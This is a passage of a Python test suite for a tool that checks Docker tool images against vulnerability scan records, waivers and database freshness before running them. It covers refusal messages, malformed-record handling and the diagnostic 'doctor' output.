            return subprocess.CompletedProcess(cmd, 0, "", "")  # the tag is not there (images._labelled asks)
        if args[:2] == ["image", "inspect"] and args[3] == "{{.Id}}":
            return subprocess.CompletedProcess(cmd, 0, IMAGE_ID + "\n", "")
        if args[:2] == ["image", "inspect"]:
            return subprocess.CompletedProcess(cmd, 0, full[args[4]] + "\n", "")
        raise AssertionError(f"unexpected docker {args}")

    monkeypatch.setattr(shutil, "which", lambda n: "/usr/bin/docker")
    monkeypatch.setattr(images.subprocess, "run", fake)


def test_the_backend_vets_the_tool_and_guard_images_a_call_asks_for(monkeypatch):
    # Pins behavior: the images a call runs come through container.Docker, and both are refused or waived there.
    _repo_built(monkeypatch, "nmap", "guard")
    # nmap is a third-party tool: the daemon's image is held against the manifest install wrote.
    fakebackend.installed("nmap", image_id=IMAGE_ID)
    _record()
    box = container.Docker(daemons.lanes())
    prof = profile.load("scout", "nmap")
    tool, guard_tag = images.tag("nmap"), images.tag("guard")
    with pytest.raises(images.ImageError, match=rf"^{tool} \({IMAGE_ID[:19]}\) is refused: its scan of "):
        box.image(prof, "eng-x")
    # The guard's refusal reaches run.py as a GuardError, which it already turns into a refused call.
    with pytest.raises(guard.GuardError, match=rf"^cannot build the egress guard: {guard_tag} \({IMAGE_ID[:19]}\) is refused: ") as caught:
        box.guard_image("eng-x")
    assert isinstance(caught.value.__cause__, images.ImageError)
    assert not audit.chain_path("eng-x").exists()
    _waiver()
    assert (box.image(prof, "eng-x"), box.guard_image("eng-x")) == (tool, guard_tag)
    assert [e["data"]["image"] for e in audit.read("eng-x") if e["kind"] == images.WAIVER] == [tool, guard_tag]


@pytest.mark.parametrize("waiver, why", [
    ({"expires": "2026-01-01"}, "expired at 2026-01-01"),
    ({"image_id": OTHER_ID}, f"names {OTHER_ID[:19]}, another image"),
    ({"reason": " "}, "gives no reason"),
    ({"expires": "next week"}, "has no expires date"),
])
def test_an_expired_or_mismatched_waiver_does_not(tmp_path, monkeypatch, waiver, why):
    _built(tmp_path, monkeypatch)
    _record()
    path = _waiver(**waiver)
    with pytest.raises(images.ImageError, match="is refused: ") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert f"the waiver {path} {why}" in str(caught.value)
    assert not audit.chain_path("eng-scan").exists()


def test_an_unscanned_image_runs_and_doctor_says_so(tmp_path, monkeypatch):
    _built(tmp_path, monkeypatch)
    # A record for another image says nothing about this one.
    _record(OTHER_ID)
    wanted = images.tag("box", tmp_path)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    assert not audit.chain_path("eng-scan").exists()
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    check = doctor.image_scans(tmp_path)
    assert (check.name, check.status) == ("image scans", doctor.WARN)
    assert check.detail == f"no scan record for box ({IMAGE_ID[:19]}); knight tools scan scans it, and until then its calls run unchecked"


def test_a_refused_image_stays_refused_when_its_id_moves_with_the_same_source(tmp_path, monkeypatch):
    # Failed before its fix: on the containerd image store a rebuild of the same folder gives a new id, the record
    # filed under the old id was not found, and the call ran with no refusal and no audit entry.
    _built(tmp_path, monkeypatch, image_id=OTHER_ID)
    full = images.source_sha256("box", tmp_path)
    old = _record(OTHER_ID, source=full)
    wanted = images.tag("box", tmp_path)
    with pytest.raises(images.ImageError, match=rf"^{wanted} \({OTHER_ID[:19]}\) is refused: its scan of "):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    with pytest.raises(images.ImageError) as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert str(caught.value) == (
        f"{wanted} ({IMAGE_ID[:19]}) is refused: it has no scan record of its own, and the scan record {old} of the same "
        f"build folder under the earlier id {OTHER_ID[:19]}, scanned 2026-10-25T08:00:00+00:00, lists 2 fixable Critical "
        f"or High findings (CVE-2026-1, CVE-2026-2); run knight tools scan to scan this id, rebuild it on a fixed base, "
        f"or write a dated waiver for this image id (no waiver at {images.waiver_path(IMAGE_ID)}; docs/tool-freshness.md)"
    )
    # A refusal writes nothing to the chain here, as one under the image's own id does not.
    assert not audit.chain_path("eng-scan").exists()


def _waiver_at(image_id):
    """A dated waiver filed under and naming `image_id`."""
    path = _home() / "waivers" / f"{image_id.removeprefix('sha256:')}.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(json.dumps({"image_id": image_id, "expires": (datetime.now(UTC) + timedelta(days=7)).isoformat(),
                                "reason": "the fixed base is not released yet; tracked in issue 67"}))
    return path


def test_a_waiver_of_the_earlier_id_does_not_follow_the_moved_id(tmp_path, monkeypatch):
    # A waiver names one image id, so the moved id is not waived: it stays refused until it is scanned or waived again.
    _built(tmp_path, monkeypatch, image_id=OTHER_ID)
    _record(OTHER_ID, source=images.source_sha256("box", tmp_path))
    _waiver_at(OTHER_ID)
    wanted = images.tag("box", tmp_path)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    with pytest.raises(images.ImageError, match="is refused: it has no scan record of its own") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert f"(no waiver at {images.waiver_path(IMAGE_ID)}; " in str(caught.value)
    assert [e["data"]["image_id"] for e in audit.read("eng-scan") if e["kind"] == images.WAIVER] == [OTHER_ID]
    # A waiver for the id it has now lets it run, and the call writes the same waiver entry as under its own record.
    waiver = _waiver_at(IMAGE_ID)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    entry = [e for e in audit.read("eng-scan") if e["kind"] == images.WAIVER][-1]
    w = json.loads(waiver.read_text())
    assert entry["data"] == {"image": wanted, "image_id": IMAGE_ID, "findings": 2, "scanned": "2026-10-25T08:00:00+00:00",
                             "expires": w["expires"], "reason": w["reason"], "waiver_sha256": hashlib.sha256(waiver.read_bytes()).hexdigest()}


def test_a_scan_of_the_current_id_decides_over_earlier_records(tmp_path, monkeypatch):
    _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    full = images.source_sha256("box", tmp_path)
    _record(OTHER_ID, source=full)
    wanted = images.tag("box", tmp_path)
    # A clean scan of the id the image has now lifts the earlier refusal.
    _record(IMAGE_ID, findings=[], scanned=_ago(1), source=full)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    assert not audit.chain_path("eng-scan").exists()
    # An earlier clean record never excuses a current one that refuses.
    _record(OTHER_ID, findings=[], scanned=_ago(1), source=full)
    _record(IMAGE_ID, source=full)
    with pytest.raises(images.ImageError, match=rf"^{wanted} \({IMAGE_ID[:19]}\) is refused: its scan of "):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    # With no scan of its own, one earlier refusing record refuses, whatever clean records sit beside it.
    third = "sha256:" + "c" * 64
    _record(third, source=full)
    images.record_path(IMAGE_ID).unlink()
    with pytest.raises(images.ImageError, match=rf"under the earlier id {third[:19]}, "):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


def test_records_of_another_source_hash_do_not_apply_to_a_changed_folder(tmp_path, monkeypatch):
    # A folder whose files changed is a new image: no earlier record applies to it, refusing or clean.
    _box(tmp_path)
    (tmp_path / "containers/box" / "Dockerfile").write_text("FROM scratch\nLABEL edition=1\n")
    before = images.source_sha256("box", tmp_path)
    _record(OTHER_ID, source=before)
    # The folder is edited back to the plain Dockerfile and built again under a new id.
    seen = _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    assert images.source_sha256("box", tmp_path) != before
    wanted = images.tag("box", tmp_path)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    assert ["image", "inspect", "--format", '{{index .Config.Labels "knight.src"}}', IMAGE_ID] in seen
    assert not audit.chain_path("eng-scan").exists()
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    unscanned = f"no scan record for box ({IMAGE_ID[:19]}); knight tools scan scans it, and until then its calls run unchecked"
    # The old folder's refusing record is held by no image now, and doctor names it.
    assert doctor.image_scans(tmp_path).detail == (f"{unscanned}; refusing scan records of ids no image holds now: {OTHER_ID[:19]}; each "
                                                   "still refuses a rebuild of its build folder under a new id until that id is scanned (knight tools scan)")
    # A clean record of the old folder does not count as a scan of the new one either, and refuses nothing.
    _record(OTHER_ID, findings=[], scanned=_ago(1), source=before)
    assert doctor.image_scans(tmp_path).detail == unscanned


def test_an_earlier_record_with_no_source_hash_is_read_as_before(tmp_path, monkeypatch):
    # Records written before scans carried the folder hash cannot be matched to a moved id, so they say nothing about it.
    seen = _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    _record(OTHER_ID)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == images.tag("box", tmp_path)
    # With no earlier record to match, the daemon is not asked for the image's label by id.
    assert [a[-1] for a in seen if a[3] != "{{.Id}}"] == [images.tag("box", tmp_path)]


def _ago(days):
    return (datetime.now(UTC) - timedelta(days=days)).isoformat()


def test_a_clean_scan_past_fourteen_days_is_stale_in_the_audit_chain_and_in_doctor(tmp_path, monkeypatch):
    # Failed before its fix: a clean record never aged, so a year-old scan kept every call quiet and
    # doctor said every image was fine, though advisories published since were never looked for.
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    wanted = images.tag("box", tmp_path)
    scanned = _ago(15)
    _record(findings=[], scanned=scanned)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    [entry] = [e for e in audit.read("eng-scan") if e["kind"] == "image_scan_stale"]
    assert entry["data"] == {"image": wanted, "image_id": IMAGE_ID, "scanned": scanned, "db_built": scanned, "max_days": 14,
                             "reason": "scanned more than 14 days ago"}
    # Written while the call's image is made ready, before its claim; it says nothing about the targets.
    assert "image_scan_stale" in decision.NO_FACT
    check = doctor.image_scans(tmp_path)
    assert (check.name, check.status) == ("image scans", doctor.WARN)
    assert check.detail == (f"scan record older than 14 days for box (scanned {scanned}); knight tools scan scans it "
                            "again, and until then its calls run on a scan that misses newer advisories")
    # A scan with no readable time is as stale as an old one.
    _record(findings=[], scanned="yesterday")
    images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert len([e for e in audit.read("eng-scan") if e["kind"] == "image_scan_stale"]) == 2


def test_a_clean_scan_within_fourteen_days_runs_quietly_and_doctor_is_ok(tmp_path, monkeypatch):
    # Pins behavior: a recent clean record writes nothing and doctor passes.
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _record(findings=[], scanned=_ago(13))
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == images.tag("box", tmp_path)
    assert not audit.chain_path("eng-scan").exists()
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.OK, "every image has a scan record with no fixable Critical or High finding")


# The database's age. Each test below failed before its fix:
# images.stale read only the scan time, so a fresh scan with an old database, with no database date, or with one that
# cannot be read ran quietly, and doctor said every image was fine.


def _stale_entries(engagement):
    return [e["data"] for e in audit.read(engagement) if e["kind"] == "image_scan_stale"]


def test_a_fresh_scan_with_a_database_past_fourteen_days_is_stale_in_the_audit_chain_and_in_doctor(tmp_path, monkeypatch):
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    wanted = images.tag("box", tmp_path)
    scanned, built = _ago(1), _ago(15)
    _record(findings=[], scanned=scanned, db_built=built)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    assert _stale_entries("eng-scan") == [{"image": wanted, "image_id": IMAGE_ID, "scanned": scanned, "db_built": built,
                                           "max_days": 14, "reason": "database older than 14 days"}]
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, f"database older than 14 days for box (database of {built}); knight "
                                            "tools scan scans it again with a fresh database, and until then its calls run "
                                            "on a scan that misses newer advisories")


UNKNOWN = ("database age unknown for box: its scan record names no readable database date, so it needs a rescan; knight "
           "tools scan scans it again, and until then its calls run on a scan of unknown age")


@pytest.mark.parametrize("db_built", [False, None, "", "last week", 20261025],
                         ids=["field-missing", "null", "empty", "not-a-time", "not-text"])
def test_a_clean_scan_with_no_readable_database_date_needs_a_rescan(tmp_path, monkeypatch, db_built):
    # A record already on disk with no database date is kept and read, never deleted, and marked as needing a rescan.
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    wanted = images.tag("box", tmp_path)
    scanned = _ago(1)
    path = _record(findings=[], scanned=scanned, db_built=db_built)
    if db_built is None:
        body = json.loads(path.read_text())
        path.write_text(json.dumps(body | {"db_built": None}))
    kept = path.read_bytes()
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted
    [entry] = _stale_entries("eng-scan")
    assert (entry["reason"], entry["scanned"], entry["max_days"]) == ("database age unknown", scanned, 14)
    assert entry["db_built"] == (None if db_built is False else db_built)
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, UNKNOWN)
    assert path.read_bytes() == kept


def test_a_database_date_in_the_future_reads_as_unreadable(tmp_path, monkeypatch):
    # Condition 2: a build time ahead of the clock by more than DB_CLOCK_SKEW cannot be the database this machine used.
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    now = datetime(2026, 11, 15, 12, 0, tzinfo=UTC)
    rec = {"scanned": now.isoformat(), "findings": []}
    assert images.DB_CLOCK_SKEW == timedelta(hours=1)
    assert images.stale_reason(rec | {"db_built": (now + timedelta(minutes=59)).isoformat()}, now) is None
    assert images.stale_reason(rec | {"db_built": (now + timedelta(minutes=61)).isoformat()}, now) == "database age unknown"
    assert images.stale_reason(rec | {"db_built": "2036-11-15T04:00:00Z"}, now) == "database age unknown"
    _record(findings=[], scanned=_ago(0), db_built=(datetime.now(UTC) + timedelta(days=30)).isoformat())
    images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert [e["reason"] for e in _stale_entries("eng-scan")] == ["database age unknown"]
    assert doctor.image_scans(tmp_path).detail == UNKNOWN


def test_database_age_unknown_and_older_than_fourteen_days_are_different_words(tmp_path, monkeypatch):
    # Condition 3: the two marks stay apart in the chain entry and in doctor.
    _built(tmp_path, monkeypatch)
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _record(findings=[], scanned=_ago(1), db_built=False)
    images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-unknown")
    unknown = doctor.image_scans(tmp_path).detail
    _record(findings=[], scanned=_ago(1), db_built=_ago(20))
    images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-old")
    old = doctor.image_scans(tmp_path).detail
    [a], [b] = _stale_entries("eng-unknown"), _stale_entries("eng-old")
    assert (a["reason"], b["reason"]) == ("database age unknown", "database older than 14 days")
    assert "database age unknown" in unknown and "older than" not in unknown
    assert "database older than 14 days" in old and "unknown" not in old


def test_a_flagged_record_with_no_database_date_still_refuses(tmp_path, monkeypatch):
    # Pins behavior: findings refuse the image whatever the record says of its database.
    _built(tmp_path, monkeypatch)
    _record(db_built=False)
    assert images.flagged(images.scan_record(IMAGE_ID))
    with pytest.raises(images.ImageError, match=r"is refused: its scan of 2026-10-25T08:00:00\+00:00 lists 2 fixable"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert not audit.chain_path("eng-scan").exists()


def test_a_fresh_scan_with_a_fresh_database_is_not_stale():
    # Pins behavior: both times inside the limit, the record reads fresh.
    now = datetime(2026, 11, 15, 12, 0, tzinfo=UTC)
    rec = {"scanned": (now - timedelta(days=13)).isoformat(), "db_built": (now - timedelta(days=14)).isoformat(), "findings": []}
    assert (images.stale_reason(rec, now), images.stale(rec, now)) == (None, False)


def _write_record(body):
    path = _home() / "freshness" / f"{IMAGE_ID.removeprefix('sha256:')}.json"
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(body if isinstance(body, str) else json.dumps(body))
    return path


GOOD = {"image_id": IMAGE_ID, "scanned": "2026-10-25T08:00:00+00:00", "findings": []}


@pytest.mark.parametrize("body, why", [
    ("{not json", "cannot be read ("),
    ([GOOD], "is not a scan of"),
    ({**GOOD, "image_id": OTHER_ID}, "is not a scan of"),
    ({**GOOD, "findings": "none"}, "is not a scan of"),
    ({**GOOD, "findings": [{"id": "CVE-2026-1"}]}, "is not a scan of"),
    ({**GOOD, "findings": [{"id": 1, "severity": "High"}]}, "is not a scan of"),
], ids=["corrupt-json", "not-an-object", "another-image-id", "findings-not-a-list", "finding-without-severity", "finding-id-not-text"])
def test_a_scan_record_that_cannot_be_trusted_refuses_the_call(tmp_path, monkeypatch, body, why):
    # Pins behavior: a record Knight cannot read as a scan of this image stops the call rather than passing it.
    _built(tmp_path, monkeypatch)
    path = _write_record(body)
    with pytest.raises(images.ImageError, match=r"; run knight tools scan again$") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert str(caught.value).startswith(f"the scan record {path} {why}")
    assert not audit.chain_path("eng-scan").exists()


@pytest.mark.parametrize("body, why", [("{not json", "cannot be read as JSON"), ("[]", "is not a JSON object")])
def test_a_waiver_that_is_not_a_json_object_does_not_apply(tmp_path, monkeypatch, body, why):
    # Pins behavior.
    _built(tmp_path, monkeypatch)
    _record()
    path = _waiver()
    path.write_text(body)
    with pytest.raises(images.ImageError, match="is refused: ") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert f"the waiver {path} {why}" in str(caught.value)
    assert not audit.chain_path("eng-scan").exists()


def test_a_waiver_that_writes_one_field_twice_does_not_apply(tmp_path, monkeypatch):
    """json keeps the last of two and says nothing, so a waiver could show an end that has passed and let a flagged image
    run on the second. Failed before: the call went on."""
    _built(tmp_path, monkeypatch)
    _record()
    path = _waiver()
    held = json.loads(path.read_text())
    ends = json.dumps(held["expires"])
    for text in (f'{{"image_id": "{IMAGE_ID}", "expires": "2026-01-01", "reason": "looked at", "expires": {ends}}}',
                 f'{{"image_id": "{IMAGE_ID}", "expires": {ends}, "reason": "looked at", "note": {{"by": "a", "by": "b"}}}}'):
        path.write_text(text)
        with pytest.raises(images.ImageError, match="is refused: ") as caught:
            images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
        assert f"the waiver {path} writes one field twice in one object" in str(caught.value) and "looked at" not in str(caught.value)
    assert not audit.chain_path("eng-scan").exists()
    page = (Path(__file__).resolve().parents[1] / "docs" / "tool-freshness.md").read_text(encoding="utf-8")
    assert "writing one field twice" in page and "holding any other field" in page


@pytest.mark.parametrize(("text", "said"), [
    (f'{{"image_id": "{IMAGE_ID}", "Expires": "2026-01-01", "expires": "2099-01-01", "reason": "looked at"}}', "holds a field that is none of image_id, expires and reason"),
    ("[" * 100_000, "cannot be read as JSON"),
], ids=["another end beside it", "nested past reading"])
def test_a_waiver_that_shows_another_end_or_cannot_be_read_does_not_apply(tmp_path, monkeypatch, text, said):
    """Knight passed over a field it does not know, so `Expires` could show an end that has passed; and a file
    nested past the parser's depth ended in a traceback."""
    _built(tmp_path, monkeypatch)
    _record()
    path = _waiver()
    path.write_text(text)
    with pytest.raises(images.ImageError, match="is refused: ") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert f"the waiver {path} {said}" in str(caught.value) and "2026-01-01" not in str(caught.value)


def test_a_waiver_with_a_bare_date_ends_at_the_start_of_that_day_in_utc():
    # Pins behavior docs/tool-freshness.md states: "expires": "2026-11-30" last applies on 2026-11-29.
    _waiver(expires="2026-11-30")
    assert images.waiver(IMAGE_ID, now=datetime(2026, 11, 29, 23, 59, 59, tzinfo=UTC))[0] is not None
    assert images.waiver(IMAGE_ID, now=datetime(2026, 11, 30, 0, 0, 0, tzinfo=UTC))[1].endswith("expired at 2026-11-30")


def test_an_image_the_daemon_loses_after_it_is_ready_is_refused(tmp_path, monkeypatch):
    # Pins behavior: with records kept, an image whose id cannot be read cannot be vetted, so it does not run.
    _built(tmp_path, monkeypatch, image_id=None)
    _record(OTHER_ID)
    wanted = images.tag("box", tmp_path)
    with pytest.raises(images.ImageError, match=rf"^the Docker daemon has no image {wanted} after it was built or found; run knight tools build$"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")


def test_with_no_record_kept_the_image_id_is_never_asked_for(tmp_path, monkeypatch):
    # Pins behavior: an empty freshness folder holds no record, so vet asks the daemon nothing more.
    seen = _built(tmp_path, monkeypatch)
    (_home() / "freshness").mkdir(parents=True)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == images.tag("box", tmp_path)
    assert [a[3] for a in seen] == ['{{index .Config.Labels "knight.src"}}']


def test_doctor_names_refused_waived_and_unbuilt_images(tmp_path, monkeypatch):
    # Pins behavior: each state doctor reports for the image scans, and which of them is a warning.
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _built(tmp_path, monkeypatch)
    _record()
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, "refused for fixable Critical or High findings with no waiver: box (2); "
                                                         "rebuild them, or see docs/tool-freshness.md for a waiver")
    _waiver()
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.OK, "running under a waiver: box (2)")
    _built(tmp_path, monkeypatch, image_id=None)
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, "not built yet: box; knight tools build, then knight tools scan")


def test_doctor_lists_an_image_refused_through_an_earlier_record_with_the_refused_and_as_waived_once_its_id_is(tmp_path, monkeypatch):
    # Failed before its fix: the moved id has no scan record of its own, so doctor listed it under "no scan record" and
    # said its calls run unchecked, while every call refuses it through the earlier id's record (images.earlier_refusal).
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _built(tmp_path, monkeypatch, image_id=OTHER_ID)
    _record(OTHER_ID, source=images.source_sha256("box", tmp_path))
    _built(tmp_path, monkeypatch, image_id=IMAGE_ID)
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.WARN, "refused for fixable Critical or High findings with no waiver: "
                                                         f"box (2, by the scan record of the earlier id {OTHER_ID[:19]}); "
                                                         "rebuild them, or see docs/tool-freshness.md for a waiver")
    # A waiver for the id it has now lets its calls run, and doctor says so, as for an image refused by its own record.
    _waiver_at(IMAGE_ID)
    check = doctor.image_scans(tmp_path)
    assert (check.status, check.detail) == (doctor.OK, f"running under a waiver: box (2, by the scan record of the earlier id {OTHER_ID[:19]})")


THIRD_ID = "sha256:" + "c" * 64


def _unlabelled(monkeypatch):
    """The daemon of _built, but its image carries no knight.src label."""
    real = images.subprocess.run

    def run(cmd, **kw):
        if dockerargv.args(cmd)[:4] == ["image", "inspect", "--format", '{{index .Config.Labels "knight.src"}}']:
            return subprocess.CompletedProcess(cmd, 0, "\n", "")
        return real(cmd, **kw)

    monkeypatch.setattr(images.subprocess, "run", run)


def test_an_unreadable_earlier_record_refuses_an_image_with_no_record_of_its_own(tmp_path, monkeypatch):
    # An unreadable earlier record was passed over, so a moved image ran, while an image's
    # own unreadable record refuses. A refusing record cut short on a full disk would have opened the gate again.
    _built(tmp_path, monkeypatch)
    cut = _home() / "freshness" / f"{OTHER_ID.removeprefix('sha256:')}.json"
    cut.parent.mkdir(parents=True, exist_ok=True)
    cut.write_text('{"image_id": "' + OTHER_ID)
    wanted = images.tag("box", tmp_path)
    with pytest.raises(images.ImageError, match=rf"^{wanted} \({IMAGE_ID[:19]}\) is refused: it has no scan record of its own, and the scan record {cut} of an earlier image cannot be read"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    with pytest.raises(images.ImageError, match=rf"run knight tools scan to scan this id, or remove {cut} \(docs/tool-freshness.md\)$"):
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    check = doctor.image_scans(tmp_path)
    assert check.status == doctor.WARN and f"box (no record of its own, and the earlier scan record {cut} cannot be read)" in check.detail, check


def test_an_image_with_its_own_readable_record_is_untouched_by_another_images_unreadable_record(tmp_path, monkeypatch):
    # An unreadable record cannot be tied to one image, so it stops only the tools
    # with no record of their own, never one whose own record can be read.
    _built(tmp_path, monkeypatch)
    _record(IMAGE_ID, findings=[], scanned=datetime.now(UTC).isoformat())
    cut = _home() / "freshness" / f"{OTHER_ID.removeprefix('sha256:')}.json"
    cut.write_text("not a record")
    wanted = images.tag("box", tmp_path)
    assert images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan") == wanted


def test_an_image_with_no_knight_src_label_is_not_matched_to_an_earlier_record(tmp_path, monkeypatch):
    # With no label there is no folder hash to match, so no earlier record
    # applies; an image under Knight's tag without the label is rebuilt by images.ensure before it could run.
    _built(tmp_path, monkeypatch)
    _record(OTHER_ID, source=images.source_sha256("box", tmp_path))
    _unlabelled(monkeypatch)
    assert images.earlier_refusal(IMAGE_ID, daemon=daemons.lanes()) is None
    assert images.vet(images.tag("box", tmp_path), daemon=daemons.lanes()) is None


def test_of_two_earlier_refusing_records_the_newer_scan_is_named(tmp_path, monkeypatch):
    # The refusal names the newest matching record.
    _built(tmp_path, monkeypatch)
    full = images.source_sha256("box", tmp_path)
    _record(OTHER_ID, source=full, scanned="2026-10-25T08:00:00+00:00")
    newer = _record(THIRD_ID, source=full, scanned="2026-10-26T08:00:00+00:00")
    assert images.earlier_refusal(IMAGE_ID, daemon=daemons.lanes())[0] == THIRD_ID
    with pytest.raises(images.ImageError, match="is refused: it has no scan record of its own") as caught:
        images.ensure("box", tmp_path, daemon=daemons.lanes(), engagement="eng-scan")
    assert f"the scan record {newer} of the same build folder under the earlier id {THIRD_ID[:19]}, scanned 2026-10-26T08:00:00+00:00" in str(caught.value)


def test_doctor_names_a_refusing_record_whose_id_no_image_holds(tmp_path, monkeypatch):
    # Such a record still refuses a rebuild of its folder under a new id, and nothing told
    # the operator; doctor names it, beside the image's own clean record.
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _built(tmp_path, monkeypatch)
    _record(IMAGE_ID, findings=[], scanned=datetime.now(UTC).isoformat())
    _record(OTHER_ID, source=images.source_sha256("box", tmp_path))
    check = doctor.image_scans(tmp_path)
    assert check.status == doctor.OK, check
    assert check.detail == (f"refusing scan records of ids no image holds now: {OTHER_ID[:19]}; each still refuses a rebuild of "
                            "its build folder under a new id until that id is scanned (knight tools scan)")


def test_the_label_is_read_with_its_output_captured_as_text_and_a_failing_daemon_says_why(tmp_path, monkeypatch):
    # The mutation of 98d25df9 (images.py 661, 669 to 671): the label's inspect captures its output as text, and a
    # daemon that refuses it raises a DaemonError naming the last line of its reason, cleaned, or "no reason given".
    _built(tmp_path, monkeypatch)
    real, kwargs, answer = images.subprocess.run, [], {}

    def run(cmd, **kw):
        if dockerargv.args(cmd)[:4] == ["image", "inspect", "--format", '{{index .Config.Labels "knight.src"}}']:
            kwargs.append(kw)
            return subprocess.CompletedProcess(cmd, 1, "", answer["stderr"])
        return real(cmd, **kw)

    monkeypatch.setattr(images.subprocess, "run", run)
    for stderr, said in (("first line\nError: no such image\n", "Error: no such image"), ("", "no reason given")):
        answer["stderr"] = stderr
        with pytest.raises(daemons.DaemonError, match=rf"could not give the knight.src label of {IMAGE_ID[:19]}: {re.escape(said)}$"):
            images.source_label(IMAGE_ID, daemon=daemons.lanes())
    assert kwargs[0]["capture_output"] is True and kwargs[0]["text"] is True and kwargs[0]["check"] is False


def test_an_earlier_search_passes_over_its_own_id_and_a_file_not_named_by_an_image_id(tmp_path, monkeypatch):
    # The mutation of 98d25df9 (images.py 690 and 691): the image's own record is never its own earlier record, and a
    # file in the folder whose name is no image id is no record at all.
    _built(tmp_path, monkeypatch)
    full = images.source_sha256("box", tmp_path)
    _record(IMAGE_ID, source=full)
    (_home() / "freshness" / "notes.json").write_text("{}")
    assert images.earlier_refusal(IMAGE_ID, daemon=daemons.lanes()) is None


def test_refusing_records_pass_over_a_file_not_named_by_an_image_id(tmp_path, monkeypatch):
    # The mutation of 98d25df9 (images.py 718): a file whose name is no image id is no record, even one that holds a
    # refusing record naming itself by that name, so it never counts as a refusing record doctor names.
    _built(tmp_path, monkeypatch)
    _record(OTHER_ID)
    stray = _home() / "freshness" / "notes.json"
    stray.write_text(json.dumps({"image_id": "sha256:notes", "image": "knight-box:x", "scanned": "2026-10-25T08:00:00+00:00",
                                 "findings": [_finding("CVE-2026-9", "Critical")]}))
    assert [other for other, _rec in images.refusing_records()] == [OTHER_ID]


def test_refusing_records_pass_over_one_that_cannot_be_read(tmp_path, monkeypatch):
    # The mutation of 98d25df9 (images.py 718): an unreadable record is left out, and the readable refusing ones are kept.
    _built(tmp_path, monkeypatch)
    _record(OTHER_ID)
    (_home() / "freshness" / f"{THIRD_ID.removeprefix('sha256:')}.json").write_text("not a record")
    assert [other for other, _rec in images.refusing_records()] == [OTHER_ID]


def test_doctor_names_no_refusing_record_an_image_holds_as_its_own(tmp_path, monkeypatch):
    # The mutation of 98d25df9 (doctor.py 277): a refusing record with a folder hash whose id the image holds is that
    # image's own refusal, listed once with the refused, never as a record no image holds.
    monkeypatch.setattr(tools, "folders", lambda root=None: ["box"])
    _built(tmp_path, monkeypatch)
    _record(IMAGE_ID, source=images.source_sha256("box", tmp_path))
    assert doctor.image_scans(tmp_path).detail == ("refused for fixable Critical or High findings with no waiver: box (2); "
